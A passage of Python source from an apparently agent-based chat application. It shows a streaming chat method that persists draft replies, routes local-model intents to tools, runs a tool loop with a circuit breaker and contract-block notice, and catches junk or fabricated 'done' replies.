        # completes before the first chunk on cloud (LLM TTFT >> SQLite
        # INSERT); on fast local Ollama the coordination wait kicks in.
        _seed_task: asyncio.Task[str] | None = None

        async def _save_assistant_msg(text: str, *, finalize: bool = True) -> None:
            """Persist (or update) the turn's assistant message.

            Fix 7 hardening (2026-04-19) + incremental-persist (2026-04-19):
            asyncio.shield protects the inner persist from outer cancellation
            (WebSocket disconnect, request timeout). Tracker flips BEFORE
            the await so the finally-block sentinel doesn't double-write on
            top. ``finalize=False`` keeps the row marked as streaming so
            the UI can render a cursor.
            """
            _assistant_save_tracker[0] = True
            # P4.7 Fix #1 (2026-05-17) — if the fire-and-forget seed task
            # hasn't completed yet, give it a brief window to land so the
            # first save UPDATEs that row instead of inserting a duplicate.
            # Skipped when no seed task (test paths) or when the seed has
            # already populated the id. 200ms ceiling is generous — typical
            # SQLite INSERT is 5-20ms; cap protects against deadlocks if
            # the seed task is wedged (e.g. KB-pipeline writer-lock).
            if _draft_message_id[0] is None and _seed_task is not None and not _seed_task.done():
                try:
                    await asyncio.wait_for(asyncio.shield(_seed_task), timeout=0.2)
                except TimeoutError:
                    # Seed wedged. Fall through to do our own INSERT.
                    log.debug("draft seed task timed out; first save will insert")
                except asyncio.CancelledError:
                    raise
                except Exception:
                    # Seed task raised. Tracker is already True; fall
                    # through to do our own INSERT (no duplicate possible
                    # because the seed exception means no row was committed).
                    log.debug("draft seed task failed; first save will insert", exc_info=True)
            try:
                # Pass the model only on finalize. Mid-stream upserts
                # don't carry it (UPDATE path treats None as "leave
                # column unchanged"); on finalize the closure has
                # whatever model_name the LLM stream surfaced via its
                # done chunk.
                _model_arg: str | None = _model_name_seen[0] if finalize else None
                if _model_arg == "":
                    _model_arg = None
                result_mid = await asyncio.shield(
                    self._memory.upsert_assistant_message(
                        conversation_id, text,
                        message_id=_draft_message_id[0],
                        streaming=not finalize,
                        model=_model_arg,
                        branch_group_id=branch_group_id,
                        provenance=(
                            {"kind": "bot_thread", "agent_key": agent_key}
                            if agent_key and finalize else None
                        ),
                    ),
                )
                if _draft_message_id[0] is None:
                    _draft_message_id[0] = result_mid
                    # Tell the TurnRegistry about the draft id so the
                    # status endpoint can surface it to a reconnecting UI.
                    if self._turn_registry is not None:
                        try:
                            self._turn_registry.set_phase(
                                conversation_id, "streaming",
                                message_id=result_mid,
                            )
                        except Exception:
                            log.debug("TurnRegistry set_phase failed", exc_info=True)
            except asyncio.CancelledError:
                raise
            except Exception:
                log.exception("assistant message persist failed (chat_stream)")
            # Phase 2 second-brain — index entity references in the
            # finalized assistant text so they surface in the wiki
            # MentionsPanel. Only on finalize so we don't re-scan every
            # streaming partial — the dedup would handle it but it
            # would still burn cycles. Mid-stream upserts skip the scan.
            if finalize:
                self._index_chat_mention(text, conversation_id)

        # Fix 4: open a mutation scope for this chat turn so we can detect
        # "9 tools fired, 0 succeeded, but the model narrated anyway".
        # Every successful tool execution calls ``note_tool_call()`` inside
        # ``_execute_tool``; the scope counts those automatically. We track
        # tools_attempted locally to distinguish a pure Q&A turn (0 tools
        # attempted, 0 tools succeeded, NOT zero-effect) from a bad turn
        # (N tools attempted, 0 tools succeeded, IS zero-effect).
        from agntspace.activity.decisions import (
            install_scope_mutations as _install_mutations,
        )
        from agntspace.activity.decisions import (
            reset_scope_mutations as _reset_mutations,
        )
        _tools_attempted: list[str] = []
        self._tools_attempted_this_turn = _tools_attempted  # exposed for _execute_tool
        _turn_mutations, _mutations_token = _install_mutations()
        _llm_progress_token = None

        # TurnRegistry: open a live-status record for this chat turn so the
        # status endpoint can answer "is the agent still working?" to a
        # reconnecting UI. Safe no-op when registry is not wired (tests).
        if self._turn_registry is not None:
            try:
                self._turn_registry.start_turn(conversation_id)
            except Exception:
                log.debug("TurnRegistry.start_turn failed", exc_info=True)
            # LLM progress → turn note (2026-09-10). A provider retry or
            # fallback is otherwise a log line nobody reads while the user
            # stares at "Thinking…". The sink writes the structured event
            # onto this turn's status row, which the UI polls every ~2.5 s.
            # ContextVar-scoped, so a background job's retry can never write
            # another conversation's note; reset in the finally below.
            try:
                from agntspace.llm.progress import set_llm_progress_sink

                _llm_progress_token = set_llm_progress_sink(
                    self._llm_progress_to_turn_note(conversation_id)
                )
            except Exception:
                log.debug("llm progress sink install failed", exc_info=True)

        # Incremental-persist seed: write an empty streaming draft row
        # immediately so a reconnecting UI NEVER sees a user message with
        # no reply row. The draft is updated by every subsequent
        # _save_assistant_msg call (same id via _draft_message_id tracker)
        # and finalized at turn end.
        #
        # P4.7 Fix #1 (2026-05-17) — fire-and-forget: spawn the seed as a
        # background task INSTEAD of awaiting it. This lets the LLM call
        # start in parallel with the SQLite INSERT, saving 5-200ms of TTFT
        # depending on writer-lock contention. _save_assistant_msg awaits
        # this task before its first INSERT to avoid duplicate rows. The
        # task wrapper captures `result_mid` into `_draft_message_id` AND
        # flips the assistant-save tracker, preserving the architectural
        # promise (one persisted assistant message per turn).
        async def _seed_draft_row() -> str:
            try:
                _seed_mid = await self._memory.upsert_assistant_message(
                    conversation_id, "", streaming=True,
                    branch_group_id=branch_group_id,
                )
            except asyncio.CancelledError:
                raise
            except Exception:
                log.debug("draft seed persist failed", exc_info=True)
                raise
            _draft_message_id[0] = _seed_mid
            _assistant_save_tracker[0] = True  # committed to a reply row
            if self._turn_registry is not None:
                try:
                    self._turn_registry.set_phase(
                        conversation_id, "thinking", message_id=_seed_mid,
                    )
                except Exception:
                    pass
            return _seed_mid

        _seed_task = asyncio.create_task(_seed_draft_row())
        # Set when the tool-calling round returned NOTHING: the rescue below
        # then runs with the tools explicitly withheld (see the junk branch).
        _empty_after_tools = False

        try:
            # ── Deliverable front door (2026-09-10) ───────────────────────
            # BEFORE any model call: a request to go and PRODUCE something
            # (research a topic and build a deck) becomes a queued, supervised
            # team job instead of a single slow call inside this turn. The
            # owner's case: a local 14B model, a 16k prompt with ~18 tool
            # definitions, two 180s timeouts, and a turn with nothing to fall
            # back on. Everything about when this fires is YAML
            # (_meta/deliverable-intent); every failure path returns None and
            # the ordinary turn runs exactly as before.
            _ack = (
                await self._gate_deliverable(
                    conversation_id, user_message, agent_key=agent_key,
                )
                if not quick_reply else ""
            )
            if _ack:
                await _save_assistant_msg(_ack)
                yield StreamChunk(delta=_ack, done=True)
                return

            # ── Local-mode fast path: intent matching BEFORE complete_with_tools ──
            # For local models, try regex-based intent matching first (instant,
            # no LLM call).  If we get a match, execute the tool and summarize
            # in ONE LLM call instead of two (complete_with_tools + stream).
            # This avoids queuing behind other Ollama requests for the expensive
            # tool-definition-laden first call that often returns junk JSON anyway.
            if self._local_mode and tool_defs and self._tool_executor and not _module_context:
                # Local models (Ollama) can't do structured tool calling
                # reliably — they return text JSON instead of tool_use blocks.
                # Skip complete_with_tools entirely: intent matching handles
                # tool calls, plain streaming handles conversation.
                # Extract last assistant message for affirmative follow-up matching
                _last_asst = None
                for _h in reversed(history):
                    if _h.role == "assistant":
                        _last_asst = _h.content
                        break
                intent = self._match_local_intent(user_message, last_assistant=_last_asst)
                if intent:
                    tool_name, tool_input = intent
                    # Inject artifact path for refinement tools
                    if _artifact and not tool_input.get("path"):
                        tool_input["path"] = _artifact["path"]
                    log.info("Local fast-path intent: %s(%s)", tool_name, json.dumps(tool_input)[:100])
                    yield StreamChunk(delta="", tool_name=tool_name, tool_status="running")
                    with agent_scope(agent_key):  # bots B2: the acting agent, for per-agent browser sessions
                        result = await self._execute_tool(tool_name, tool_input)
                    await self._capture_artifact(conversation_id, tool_name, result)
                    await self._record_pulse("tool_use", f"{tool_name} (intent)")
                    # Rule 13 — surface the local intent-routed tool call in the
                    # activity stream (mirrors chat()); without this, chat_stream
                    # tool calls were in /decisions but invisible to /activity +
                    # get_relationship_context (the agent's world model).
                    self._log_activity(
                        "tool", "invoked", f"{tool_name} (intent)",
                        {"tool": tool_name, "input_keys": list(tool_input.keys()),
                         "via": "local_intent"},
                        importance="low",
                    )
                    yield StreamChunk(delta="", tool_name=tool_name, tool_status="done")
                    result_json = self._format_tool_result_for_context(result, tool_name)
                    # Summarization runs WITHOUT conversation history. Prior
                    # turns (especially earlier hallucinations on the same
                    # channel thread) poison the summary — small local models
                    # pattern-match off their own past confabulations and
                    # reproduce them instead of reading the tool result.
                    # The prompt below carries everything the LLM needs:
                    # the user's question + the actual tool output + a
                    # tight instruction to report ONLY what was returned.
                    summary_msgs = [
                        LLMMessage(
                            role="user",
                            content=(
                                f"User question: {user_message}\n\n"
                                f"The tool `{tool_name}` ran and returned this JSON:\n"
                                f"{result_json}\n\n"
                                "Reply to the user with ONLY the facts in that JSON. "
                                "Do NOT invent any data. Do NOT ask for permission or "
                                "confirmation — the tool already ran. Do NOT mention "
                                "drafting, writing, or any prior context. If the JSON "
                                "shows an empty result, say so plainly. Keep it to "
                                "1-3 sentences."
                            ),
                        ),
                    ]
                    full_response = ""
                    async for chunk in self._llm.stream(messages=summary_msgs, system=_effective_system, **_mkw):
                        full_response += chunk.delta
                        yield chunk
                        if chunk.done:
                            if chunk.response and chunk.response.model:
                                _model_name_seen[0] = chunk.response.model
                            await _save_assistant_msg(_sanitize_assistant_text(full_response))
                    return
                else:
                    # Recall short-circuit (streaming, 2026-06-24): when retrieval
                    # already injected the answer (open-loops, ranked #1) into
                    # _effective_system, STREAM a plain answer from it instead of
                    # the knowledge-fallback complete_with_tools below — which a
                    # weak/slow model grinds on until the request TIMES OUT (the
                    # "reply did not complete" the user saw via the UI stream).
                    # Recall questions are answered from context; action queries
                    # matched an intent above. This is the streaming twin of the
                    # chat() short-circuit (the UI uses THIS path).
                    if getattr(self, "_last_recall_injected", False):
                        _recall_full = ""
                        async for chunk in self._llm.stream(
                            messages=list(history), system=_effective_system, **_mkw,
                        ):
                            _recall_full += chunk.delta
                            yield chunk
                            if chunk.done:
                                if chunk.response and chunk.response.model:
                                    _model_name_seen[0] = chunk.response.model
                                await _save_assistant_msg(_sanitize_assistant_text(_recall_full))
                        self._log_activity(
                            "recall", "answered",
                            "answered from injected memories (local stream)",
                            {"chars": len(_recall_full)}, importance="low",
                        )
                        return

                    # No command intent matched. Before the legacy
                    # regex-or-nothing dead-end (which made the agent refuse
                    # vault-content questions blind), check whether this is a
                    # question about the user's OWN vault content. If so, run
                    # ONE narrowed search-tool round so the model can search +
                    # report honestly (2026-06-17 architectural fix). Existing
                    # guards apply: an invalid/hallucinated tool name or no
                    # tool call falls through to the plain-streaming dead-end
                    # below, so the worst case is never worse than before.
                    _kfb = self._maybe_knowledge_fallback_tools(user_message, tool_defs)
                    if _kfb is not None:
                        _search_defs, _search_system = _kfb
                        _kfb_resp = None
                        try:
                            _kfb_resp = await self._llm.complete_with_tools(
                                messages=[LLMMessage(role="user", content=user_message)],
                                tools=_search_defs,
                                system=_search_system,
                                **_mkw,
                            )
                        except Exception:
                            log.debug(
                                "local knowledge-fallback complete_with_tools raised",
                                exc_info=True,
                            )
                        _kfb_call = None
                        if _kfb_resp and _kfb_resp.tool_calls:
                            _valid = {t["name"] for t in _search_defs}
                            for _tc in _kfb_resp.tool_calls:
                                if _tc.name in _valid:
                                    _kfb_call = _tc
                                    break
                        if _kfb_call is not None:
                            _kfb_name = _kfb_call.name
                            _kfb_input = dict(_kfb_call.input or {})
                            log.info(
                                "Local knowledge-fallback: %s(%s)",
                                _kfb_name, json.dumps(_kfb_input)[:100],
                            )
                            yield StreamChunk(delta="", tool_name=_kfb_name, tool_status="running")
                            with agent_scope(agent_key):  # bots B2: the acting agent, for per-agent browser sessions
                                _kfb_result = await self._execute_tool(_kfb_name, _kfb_input)
                            await self._capture_artifact(conversation_id, _kfb_name, _kfb_result)
                            await self._record_pulse("tool_use", f"{_kfb_name} (knowledge-fallback)")
                            # Rule 13 — make the agent (and SkillSchool) aware the
                            # model-driven knowledge fallback fired. The `via` +
                            # `reason` carry the SIGNAL that the deterministic
                            # intent router didn't cover this phrasing, so a future
                            # self-improvement loop can propose a new intent.
                            # Low importance: routine for any non-pattern content
                            # question (visible in /activity + daily summary, no toast).
                            self._log_activity(
                                "tool", "invoked", f"{_kfb_name} (knowledge-fallback)",
                                {"tool": _kfb_name, "input_keys": list(_kfb_input.keys()),
                                 "via": "knowledge_fallback",
                                 "reason": "no_command_intent_matched",
                                 "question_preview": (user_message or "")[:120]},
                                importance="low",
                            )
                            yield StreamChunk(delta="", tool_name=_kfb_name, tool_status="done")
                            _kfb_json = self._format_tool_result_for_context(_kfb_result, _kfb_name)
                            _kfb_summary_msgs = [
                                LLMMessage(role="user", content=(
                                    f"User question: {user_message}\n\n"
                                    f"The tool `{_kfb_name}` searched the user's vault and returned:\n"
                                    f"{_kfb_json}\n\n"
                                    "Answer using ONLY what that JSON contains. If it is empty "
                                    "or has no relevant hits, say plainly that you searched their "
                                    "notes/vault and found nothing on this — do NOT refuse, do "
                                    "NOT ask them to provide the content, do NOT invent data. "
                                    "Keep it to 1-3 sentences."
                                )),
                            ]
                            _kfb_full = ""
                            async for chunk in self._llm.stream(
                                messages=_kfb_summary_msgs, system=_effective_system,
                                **_mkw,
                            ):
                                _kfb_full += chunk.delta
                                yield chunk
                                if chunk.done:
                                    if chunk.response and chunk.response.model:
                                        _model_name_seen[0] = chunk.response.model
                                    await _save_assistant_msg(_sanitize_assistant_text(_kfb_full))
                            return
                    # Genuinely no tool path (chit-chat / general knowledge /
                    # model declined to search) — plain conversational streaming.
                    # One keyword is enough to keep the tools (2026-12-14):
                    # _relevant_tools_for_turn already applied that bar, so a
                    # ledger question with one finance keyword arrives here
                    # with list_line_items in _relevant_names.
                    if set(_relevant_names) & valid_tools:
                        # The message is about a tool this turn can offer
                        # (2026-11-21). It goes to the tool loop below. Plain
                        # streaming here told the model it had no tools, and
                        # it told the user to do the work by hand. In local
                        # mode the chat model is None, so the budget above did
                        # not recognise the turn as local: apply it now, or
                        # the loop would carry the full schema.
                        log.info("Local mode: message is about an offered tool, keeping the tool loop")
                        tool_defs = self._budget_tools_for_local(
                            chat_model, tool_defs, relevant=_relevant_names, force_local=True,
                        )
                        valid_tools = {t["name"] for t in tool_defs} if tool_defs else set()
                    else:
                        log.info("Local mode: no intent/knowledge match, skipping tool loop for plain streaming")
                        tool_defs = None  # signals "skip tool loop" below
                        # Tell the model not to attempt tool calls in text —
                        # the system prompt mentions tools but we're streaming
                        # without tool support now.
                        _effective_system = (_effective_system or "") + "\n\n" + self._local_no_tools_note()

            if tool_defs and self._tool_executor:
                # Tool-enabled path: run tool loop non-streaming, then stream the final answer
                messages = list(history)
                max_rounds = 5
                # tool_name → raw result object. Wire format truncates via the
                # helper at injection time; in-process state keeps full payload
                # so summarization re-runs on fresh data, not on already-truncated.
                last_tool_results: dict[str, object] = {}
                # Per-turn aggregate tool-result budget (insurance): bounds the
                # SUM of tool output injected across all rounds of THIS turn, so
                # a turn that fires many tools can't crowd the context window
                # even though each result is individually capped. See
                # _format_tool_result_for_context + tool-result-limits config.
                _turn_tool_budget = self._new_turn_tool_budget(
                    self._load_tool_result_limits_config(),
                )
                # Fix 5: per-round error counts for the circuit breaker.
                # A "round error" is a tool result dict with an "error" key.
                _round_error_counts: list[int] = []
                _round_total_counts: list[int] = []
                _recovery_rules = self._load_chat_recovery_rules() or {}
                _cb = {
                    **self._RECOVERY_DEFAULTS["circuit_breaker"],
                    **(_recovery_rules.get("circuit_breaker") or {}),
                }

                for _round_idx in range(max_rounds):
                    # Stream the round instead of awaiting the whole reply
                    # (2026-08-05). complete_with_tools returns only when the
                    # response is COMPLETE, so on a tool-using turn the final
                    # answer was fully generated before the user could see a
                    # character of it — measured live at 31.3s of a 31.4s
                    # turn, then "streamed" in 12-char slices instantly. The
                    # wait was never the tools; it was generation nobody could
                    # watch.
                    #
                    # We cannot know whether a round is prose or a tool call
                    # until it ends, so text is emitted EAGERLY and retracted
                    # via `replace_after` if the round turns out to be
                    # narration in front of a tool call. That keeps the
                    # existing contract — only the final answer is shown and
                    # persisted — while the common case (the last round, which
                    # is pure prose) streams for real.
                    _round_emitted = 0
                    response = None
                    # Tools asked for with request_tools join from this round on.
                    _wider = cloud_tools.widen(tool_defs, _full_tool_defs, self._namespace_resolver())
                    if _wider is not None:
                        tool_defs = _wider
                        valid_tools = {t["name"] for t in tool_defs}
                    async for _rc in self._llm.stream_with_tools(
                        messages=messages,
                        tools=tool_defs,
                        system=_effective_system,
                        **self._tool_round_kwargs(_mkw),
                    ):
                        if _rc.done:
                            response = _rc.response
                            break
                        if _rc.delta:
                            _round_emitted += len(_rc.delta)
                            yield _rc
                    if response is None:
                        # A provider that ended without a terminal chunk. Treat
                        # it as an empty round rather than crashing the turn —
                        # the junk/recovery paths below already know how to
                        # answer for a model that said nothing useful.
                        log.warning("stream_with_tools ended with no terminal chunk")
                        response = LLMResponse(content="", model="")

                    if not response.tool_calls:
                        repair = _protocol_repair.retry(
                            response.content, valid_tools,
                            narrated=bool(_extract_narrated_tool_call(response.content, valid_tools)),
                            execution_pending=bool(_confirm_note and self._has_unconsumed_confirmation(conversation_id, user_message)),
                        )
                        # A zero-tool reply is reviewed for an unverified "done"
                        # claim on a module page, and (2026-11-21) on a local turn
                        # that was offered a tool the message is about: measured
                        # live, a 14B model answered "I have added him to your
                        # contacts" with upsert_contact in hand and no call made.
                        if (
                            repair is None
                            and (_module_context or set(_relevant_names) & valid_tools)
                            and not last_tool_results
                        ):
                            if await self._review_zero_tool_reply(_protocol_repair, user_message, response.content, conversation_id, _mkw):
                                repair = _protocol_repair.retry(response.content, valid_tools, execution_pending=True)
                        if repair is not None:
                            if _round_emitted:
                                yield StreamChunk(delta="", replace_after=_round_emitted)
                                _round_emitted = 0
                            if not repair:
                                notice = protocol_failure_message()
                                await _save_assistant_msg(notice)
                                yield StreamChunk(delta=notice)
                                yield StreamChunk(delta="", done=True)
                                return
                            messages.extend([
                                LLMMessage(role="assistant", content=response.content),
                                LLMMessage(role="user", content=_protocol_repair.instruction),
                            ])
                            continue

                    if response.tool_calls:
                        # The text this round produced was narration in front
                        # of a tool call, which this loop has never shown. Take
                        # it back before anything else can append to it.
                        if _round_emitted:
                            yield StreamChunk(delta="", replace_after=_round_emitted)
                            _round_emitted = 0
                        # Validate tool names — local models may hallucinate
                        invalid = [tc for tc in response.tool_calls if tc.name not in valid_tools]
                        if invalid:
                            log.warning(
                                "Hallucinated tool calls: %s — falling back to conversation",
                                ", ".join(tc.name for tc in invalid),
                            )
                            break  # fall through to streaming

                        # Detect repeated tool call (local models loop instead of summarizing)
                        repeated = any(tc.name in last_tool_results for tc in response.tool_calls)
                        if repeated and self._local_mode:
                            log.info("Local model repeated tool call — summarizing previous result")
                            # Use the last tool result to generate a summary.
                            # last_tool_results stores the raw payload; route
                            # through the truncate-and-stash helper so the LLM
                            # gets a placeholder + handle for oversized results.
                            tool_name = response.tool_calls[0].name
                            result_json = self._format_tool_result_for_context(
                                last_tool_results[tool_name], tool_name,
                            )
                            summary_msgs = list(history) + [
                                LLMMessage(
                                    role="user",
                                    content=f"I asked: {user_message}\n\nThe tool `{tool_name}` returned:\n{result_json}\n\nSummarize this result concisely for the user.",
                                ),
                            ]
                            full_response = ""
                            async for chunk in self._llm.stream(messages=summary_msgs, system=_effective_system, **_mkw):
                                full_response += chunk.delta
                                yield chunk
                                if chunk.done:
                                    if chunk.response and chunk.response.model:
                                        _model_name_seen[0] = chunk.response.model
                                    await _save_assistant_msg(_sanitize_assistant_text(full_response))
                            return

                        messages.append(LLMMessage(
                            role="assistant",
                            content=response.raw_content or response.content,
                        ))

                        _any_blocked = False
                        _round_errors = 0
                        _round_total = 0
                        # Turn-registry phase: tool loop is now executing.
                        if self._turn_registry is not None:
                            try:
                                self._turn_registry.set_phase(conversation_id, "tool")
                            except Exception:
                                pass
                        for tc in response.tool_calls:
                            log.info("Tool call (stream): %s(%s)", tc.name, json.dumps(tc.input)[:100])
                            _tools_attempted.append(tc.name)  # Fix 4: zero-effect tracking
                            yield StreamChunk(delta="", tool_name=tc.name, tool_status="running")
                            # Time the per-tool dispatch so the conversation
                            # trace shows duration alongside the result.
                            import time as _time_local
                            _tool_t0 = _time_local.perf_counter()
                            with agent_scope(agent_key):  # bots B2: the acting agent, for per-agent browser sessions
                                result = await self._execute_tool(
                                    tc.name, tc.input,
                                    attribution=getattr(response, "attribution", None),
                                )
                            _tool_dur_ms = int((_time_local.perf_counter() - _tool_t0) * 1000)
                            await self._capture_artifact(conversation_id, tc.name, result)
                            await self._record_pulse("tool_use", f"{tc.name}")
                            # In-process state keeps the FULL payload (raw object)
                            # so downstream summarization paths (repeated-call,
                            # junk-fallback) can re-truncate fresh against the
                            # LLM-context limits — wire format ≠ in-process state.
                            last_tool_results[tc.name] = result
                            yield StreamChunk(delta="", tool_name=tc.name, tool_status="done")
                            # Confirmation gate (2026-08-04): a gated call
                            # surfaces the inline Approve/Decline bar via an
                            # event-shaped chunk. Channels/CLI consumers see
                            # an empty-delta no-op; the LLM's relay text is
                            # their surface.
                            _conf_frame = self._confirmation_frame_for(result, tc.name)
                            if _conf_frame is not None:
                                yield StreamChunk(delta="", confirmation_request=_conf_frame)
                            _connect_frame = self._connect_frame_for(result, tc.name)
                            if _connect_frame is not None:
                                yield StreamChunk(delta="", connect_request=_connect_frame)
                            _draft_frame = self._draft_frame_for(result)
                            if _draft_frame is not None:
                                yield StreamChunk(delta="", routine_draft=_draft_frame)
                            _cmd_frame = self._command_frame_for(result)
                            if _cmd_frame is not None:
                                yield StreamChunk(delta="", command_result=_cmd_frame)
                            _scr_frame = self._screen_frame_for(result)
                            if _scr_frame is not None:
                                yield StreamChunk(delta="", browser_screen=_scr_frame)
                            # Lifts AND strips the deck html — see _deck_frame_for.
                            _deck_frame = self._deck_frame_for(result)
                            if _deck_frame is not None:
                                yield StreamChunk(delta="", deck_preview=_deck_frame)
                            messages.append(LLMMessage(
                                role="tool",
                                content=self._format_tool_result_for_context(
                                    # Strip the heavy UI payloads FIRST. A deck's
                                    # HTML left in the result crosses the inline
                                    # budget, so the model receives a stash handle
                                    # instead of the path and slide count — and
                                    # then answers from nothing. In chat_stream
                                    # the frame lifter has already popped it and
                                    # this is a no-op; chat() has no frames.
                                    self._strip_frame_payloads(result),
                                    tc.name, turn_budget=_turn_tool_budget,
                                ),
                                tool_call_id=tc.id,
                            ))
                            # Tool trace persistence — every tool call leaves
                            # a role="tool" row in conversation history so the
                            # chat UI can render it as an expandable card even
                            # after the user reloads or the WebSocket dropped.
                            _tool_succeeded = not (
                                isinstance(result, dict) and result.get("error")
                            )
                            _tool_status = "ok" if _tool_succeeded else "failed"
                            try:
                                await asyncio.shield(
                                    self._memory.add_tool_message(
                                        conversation_id, tc.name, tc.input or {}, result or {},
                                        status=_tool_status, duration_ms=_tool_dur_ms,
                                    ),
                                )
                            except asyncio.CancelledError:
                                raise
                            except Exception:
                                log.debug("tool message persist failed", exc_info=True)
                            # TurnRegistry bookkeeping
                            if self._turn_registry is not None:
                                try:
                                    self._turn_registry.note_tool(
                                        conversation_id, tc.name, succeeded=_tool_succeeded,
                                    )
                                except Exception:
                                    pass
                            if isinstance(result, dict) and result.get("contract_blocked"):
                                _any_blocked = True
                            # Fix 5: per-round error tally for circuit breaker.
                            _round_total += 1
                            if tool_call_failed(result):
                                _round_errors += 1

                        _round_error_counts.append(_round_errors)
                        _round_total_counts.append(_round_total)

                        # Fix 5: error-fatigue circuit breaker. After
                        # min_rounds_before_break rounds, compute the error
                        # rate over the sliding window. If the LLM is stuck
                        # in a spin of failing tools, break out and let
                        # _run_chat_recovery summarise what happened —
                        # don't trust the LLM to narrate honestly after
                        # its fourth consecutive error dict.
                        _min_rounds = int(_cb.get("min_rounds_before_break", 2))
                        _threshold = float(_cb.get("error_rate_threshold", 0.6))
                        _window = int(_cb.get("window_size_rounds", 2))
                        if len(_round_error_counts) >= _min_rounds and _threshold > 0.0:
                            _win_errors = sum(_round_error_counts[-_window:])
                            _win_total = sum(_round_total_counts[-_window:])
                            if _win_total > 0:
                                _rate = _win_errors / _win_total
                                if _rate >= _threshold:
                                    log.warning(
                                        "Circuit breaker fired: window error rate %.2f >= %.2f (%d/%d)",
                                        _rate, _threshold, _win_errors, _win_total,
                                    )
                                    _success_total = sum(_round_total_counts) - sum(_round_error_counts)
                                    _error_total = sum(_round_error_counts)
                                    _recovery_text = ""
                                    async for _ch in self._run_chat_recovery(
                                        messages=messages,
                                        system=_effective_system,
                                        trigger="circuit_broken",
                                        tools_attempted=list(_tools_attempted),
                                        success_count=_success_total,
                                        error_count=_error_total,
                                        model=chat_model,
                                    ):
                                        _recovery_text += _ch.delta
                                        if _ch.response is not None and _ch.response.model:
                                            _model_name_seen[0] = _ch.response.model  # the saved row names its model
                                        yield _ch
                                    if _recovery_text.strip():
                                        await _save_assistant_msg(
                                            _sanitize_assistant_text(_recovery_text)
                                        )
                                    return

                        # If any tool was contract-blocked, tell the user
                        # immediately instead of letting the LLM loop and
                        # retry (which shows as infinite "thinking").
                        if _any_blocked:
                            _block_msg = (
                                "I can't perform that action — it's blocked by "
                                "your Contract settings. You can change the "
                                "permission in the Contract Editor (Settings → "
                                "Contract) if you'd like to allow it."
                            )
                            for i in range(0, len(_block_msg), 12):
                                yield StreamChunk(delta=_block_msg[i:i + 12])
                            await _save_assistant_msg(_block_msg)
                            yield StreamChunk(delta="", done=True)
                            return

                        continue

                    # The final text response — ALREADY on screen, streamed
                    # above as the model produced it.
                    final_text = response.content
                    # The reply hook may rewrite what the user sees, and the
                    # raw text is already rendered — so a hook that actually
                    # changes something has to retract it. No-op hooks (the
                    # common case: no plugins) cost nothing.
                    # Unwrap BEFORE the hook, and compare the result to
                    # what was actually streamed — so an unwrapped envelope
                    # retracts and re-renders through the same machinery a
                    # rewriting hook uses.
                    _hooked = await self._apply_reply_hook(
                        _unwrap_answer_envelope(final_text), conversation_id
                    )
                    if _hooked != final_text and _round_emitted:
                        yield StreamChunk(delta="", replace_after=_round_emitted)
                        _round_emitted = 0
                        for i in range(0, len(_hooked), 12):
                            yield StreamChunk(delta=_hooked[i:i + 12])
                        _round_emitted = len(_hooked)
                    final_text = _hooked
                    # Detect junk output (raw JSON tool calls, empty braces).
                    # Cloud models can also emit tool-call JSON as text, so
                    # check unconditionally — not just in local mode.
                    is_junk = _is_junk_assistant_text(final_text) or _echoes_tool_result(
                        final_text, last_tool_results
                    )
                    if is_junk:
                        # Per-model health evidence (llm/junk) — one emit
                        # covers both branches below (summarize-rescue and
                        # fall-to-plain-streaming). Same details shape as
                        # provider.py's llm/error events. Streamed chunks and
                        # response objects echo the BARE model id; stamp the
                        # resolved routing form cost_log uses so junk and
                        # calls land in one health bucket.
                        _junk_model = self._resolved_model_form(
                            (_model_name_seen[0] if _model_name_seen and _model_name_seen[0] else "")
                            or getattr(response, "model", "")
                            or ""
                        )
                        if _junk_model:
                            self._log_activity(
                                "llm", "junk", f"{_junk_model} returned junk output",
                                {"model": _junk_model, "path": "chat_stream"},
                                importance="medium",
                            )
                    if is_junk and _round_emitted:
                        # Junk was streamed as it was produced — raw tool-call
                        # JSON, empty braces. Both branches below replace it,
                        # so retract it from the bubble first.
                        yield StreamChunk(delta="", replace_after=_round_emitted)
                        _round_emitted = 0
                    if is_junk and last_tool_results:
                        log.info("Empty response after tool call — summarizing")
                        tool_name, _raw_result = next(iter(last_tool_results.items()))
                        result_json = self._format_tool_result_for_context(_raw_result, tool_name)
                        summary_msgs = list(history) + [
                            LLMMessage(
                                role="user",
                                content=f"I asked: {user_message}\n\nThe tool `{tool_name}` returned:\n{result_json}\n\nSummarize this result concisely for the user.",
                            ),
                        ]
                        full_response = ""
                        async for chunk in self._llm.stream(messages=summary_msgs, system=_effective_system, **_mkw):
                            full_response += chunk.delta
                            yield chunk
                            if chunk.done:
                                if chunk.response and chunk.response.model:
                                    _model_name_seen[0] = chunk.response.model
                                await _save_assistant_msg(_sanitize_assistant_text(full_response))
                        return

                    # Junk output with no tool results. Two different things
                    # land here and they need opposite answers (2026-09-10).
                    # The discriminator is what the model EMITTED, never where
                    # it runs:
                    #   * junk SYNTAX — "{}", "[]", a bare tool-call JSON blob.
                    #     The model answered; it just cannot express a tool
                    #     call. Re-asking without tools is the rescue this
                    #     branch was written for, and it stays.
                    #   * NOTHING AT ALL — an empty string, after the provider
                    #     already exhausted its own retries. That is a FAILED
                    #     CALL, not a model that cannot use tools, and
                    #     re-asking without tools removes the very capability
                    #     the turn needed. Measured: "research the Nepal flood
                    #     and make a PowerPoint" on a local qwen2.5:14b hit the
                    #     180 s timeout twice; the tool-less re-ask then wrote
                    #     a pretend `create_presentation(...)` call as prose
                    #     and told the user the deck was drafted. Nothing had
                    #     been researched and no file existed. Rule 16 — the
                    #     honest answer is that the call failed.
                    if is_junk:
                        # BOTH shapes fall through to the tool-less rescue below.
                        # An earlier cut raised here for the EMPTY case, and that
                        # was wrong twice over (measured 2026-09-10 on the owner's
                        # vault): a local model times out on the tool-laden first
                        # call for ANY message, so "status?" and "where is the
                        # link" - questions needing no tool at all - died with a
                        # hard error, when the rescue would have answered them.
                        # The fabrication that raise was written to stop is NOT
                        # caused by re-asking; it is caused by re-asking WITHOUT
                        # SAYING the tools are gone, so the model narrates work it
                        # never did. `_empty_after_tools` carries that fact into
                        # the rescue's system prompt, and the honest error still
                        # fires if the rescue ALSO comes back empty.
                        _empty_after_tools = not (final_text or "").strip()
                        log.info(
                            "Junk output from model (%s) — falling to plain streaming%s",
                            repr(final_text.strip()),
                            " (empty; tools withheld on the retry)" if _empty_after_tools else "",
                        )
                        break

                    # No chunking here any more: the text reached the client as
                    # the model generated it. The 12-char slicing this replaced
                    # ran AFTER the full response had arrived, so it only ever
                    # simulated streaming — it cost the user the entire
                    # generation time in silence and then replayed it instantly.
                    # A round whose text somehow never got emitted (a provider
